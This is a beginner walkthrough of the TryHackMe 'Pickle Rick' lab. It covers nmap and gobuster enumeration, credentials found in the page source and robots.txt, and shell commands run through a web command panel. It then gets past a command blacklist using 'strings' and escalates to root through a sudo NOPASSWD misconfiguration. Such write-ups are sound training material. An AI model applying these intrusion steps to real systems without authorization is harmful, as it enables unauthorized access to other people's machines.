My tryhackme  profile link https://tryhackme.com/p/fuzailmansuri345

 Room Information

| Room | Pickle Rick |
|---|---|
| Platform | TryHackMe |
| Difficulty | Easy |
| Topics | Web Enumeration, Command Injection, Linux Privilege Escalation |

---

# Objective

Help Rick turn himself back into a human by finding the three secret ingredients hidden on the target machine.

---

# Target IP

```bash
10.49.131.199
```
<img width="1920" height="1080" alt="Screenshot (3)" src="https://github.com/user-attachments/assets/31519a1c-7360-421f-a22b-c578607fbb8b" /

---

# Step 1 — Nmap Scan

First, I started with an Nmap scan to identify open ports and services running on the target machine.

 Command Used

```bash
nmap -A 10.49.131.199
```

 Screenshot
<img width="1920" height="1080" alt="image" src="https://github.com/user-attachments/assets/1fa523fc-ce81-4d55-8122-eb71d8400789" /

Initial Nmap scan showing open ports and services running on the target machine.
open ports 22 ssh and 80 webserver
---

# Step 2 — Checking the Website

I opened the website in the browser and found a Rick and Morty themed webpage.

While checking the page source, I found a hidden comment containing a username.

 Username Found


R1ckRul3s

---

# Step 3 — robots.txt Enumeration

Next, I checked the `robots.txt` file.

 URL

```text
http://10.49.131.199/robots.txt
```

Inside the file, I found a password.

 Password Found

```text
Wubbalubbadubdub
```

 Screenshot
<img width="1920" height="1080" alt="Screenshot (4)" src="https://github.com/user-attachments/assets/9919feb0-791e-4d48-ad4c-e22c9b895d40" /


 
 Password discovered inside the robots.txt file during enumeration.

---

# Step 4 — Directory Enumeration with Gobuster

I used Gobuster to discover hidden directories on the web server.

 Command Used

```bash
gobuster dir -u http://10.49.131.199 -w /usr/share/wordlists/dirb/big.txt
```
<img width="1920" height="1080" alt="Screenshot (5)" src="https://github.com/user-attachments/assets/5ec1569b-24d1-4150-8f0b-36446841639a" /


 Gobuster directory enumeration revealing hidden directories on the web server.


---

# Step 5 — Accessing the Login Portal

Using the credentials discovered earlier:

| Username | Password |
|---|---|
| R1ckRul3s | Wubbalubbadubdub |

I successfully logged into the portal and gained access to a command execution panel.

<img width="1920" height="1080" alt="Screenshot (9)" src="https://github.com/user-attachments/assets/967f7b2d-5449-488b-b3fc-56c53c817e45" /

 Successfully logged into the portal using discovered credentials.

---

# Step 6 — Command Execution

Inside the portal, I tested Linux commands.

 Commands Used

```bash
whoami
pwd
```

 Output

```text
www-data
/var/www/html
```

This confirmed that the portal allowed remote command execution as the `www-data` user.

---

# Step 7 — Linux Enumeration

I listed all files inside the current directory.

 Command Used

```bash
ls -la
```

 Important Files Found

```text
Sup3rS3cretPickl3Ingred.txt
clue.txt
```

---

# Step 8 — Command Filter Bypass

Commands like:

```bash
cat
head
```

were blocked by the application.

However, the `strings` command still worked and allowed me to read file contents.

 Command Used

```bash
strings Sup3rS3cretPickl3Ingred.txt
```
<img width="1920" height="1080" alt="Screenshot (43)" src="https://github.com/user-attachments/assets/7db7bfde-affb-4e13-bde7-8ec0ed2351d4" /

 First Ingredient

```text
Got the first flagg
```

<img width="1920" height="1080" alt="Screenshot (50)" src="https://github.com/user-attachments/assets/bc1eb832-bbde-49eb-bb5c-9a84eaf692fc" /


 Using the `strings` command to bypass command filtering and read the first ingredient file.

---

# Step 9 — Privilege Escalation

I checked the sudo permissions of the current user.

 Command Used

```bash
sudo -l
```
<img width="1920" height="1080" alt="Screenshot (44)" src="https://github.com/user-attachments/assets/e75efbc2-4b7c-48c7-958e-a49175fd2038" /

The output revealed:

```text
(ALL) NOPASSWD: ALL
```

This meant the `www-data` user could run any command as root without requiring a password.

 Screenshot

 Misconfigured sudo permissions allowing privilege escalation to root.

---

# Step 10 — Verifying Root Access

I verified root privileges using:

 Command Used

```bash
sudo whoami
```
<img width="1920" height="1080" alt="Screenshot (45)" src="https://github.com/user-attachments/assets/05efbd5a-bbee-446e-ad9a-28bad73a615b" /

 Output

```text
root
```

---

# Step 11 — Finding the Second Ingredient

I checked the `/home` directory.

 Command Used

```bash
sudo ls /home
```

 Output

```text
rick
ubuntu
```

Inside Rick's home directory, I found another ingredient file.

 Command Used

```bash
sudo ls /home/rick
```

 File Found

```text
second ingredients
```

Because the filename contained spaces, I used double quotes while reading it.

 Command Used

```bash
sudo strings "/home/rick/second ingredients"
```
<img width="1920" height="1080" alt="Screenshot (51)" src="https://github.com/user-attachments/assets/cab76e09-9381-4b45-9a0d-52195a3efef0" /

 Second Ingredient

```text
flag 2
```

---

# Step 12 — Finding the Final Ingredient

I checked the root directory.

 Command Used


sudo ls /root

<img width="1920" height="1080" alt="Screenshot (52)" src="https://github.com/user-attachments/assets/16d3ed80-8767-450b-95d8-d891e2f0aa2d" /

 File Found

```text
3rd.txt
```

Reading the file:

 Command Used

```bash
sudo strings /root/3rd.txt
```

 Third Ingredient

```text
flag 3
```

---

# Room Completed

Successfully completed the Pickle Rick room.

 Screenshot

<img width="1920" height="1080" alt="Screenshot (55)" src="https://github.com/user-attachments/assets/cf441823-3e1d-4498-b39b-7577ee701cb2" /



 Successfully completed the Pickle Rick room on TryHackMe.

---

# Key Takeaways

- Importance of source code review
- robots.txt information disclosure
- Directory enumeration using Gobuster
- Command injection basics
- Linux enumeration techniques
- Command blacklist bypass using `strings`
- Privilege escalation using misconfigured sudo permissions

---

# Tools Used

- Nmap
- Gobuster
- Burp Suite
- Linux Command Line
- strings
- sudo

---

# Final Thoughts

This room was a great beginner-friendly introduction to:

- web exploitation
- Linux privilege escalation
- enumeration methodology
- command injection

It demonstrated how small information leaks can eventually lead to full system compromise.
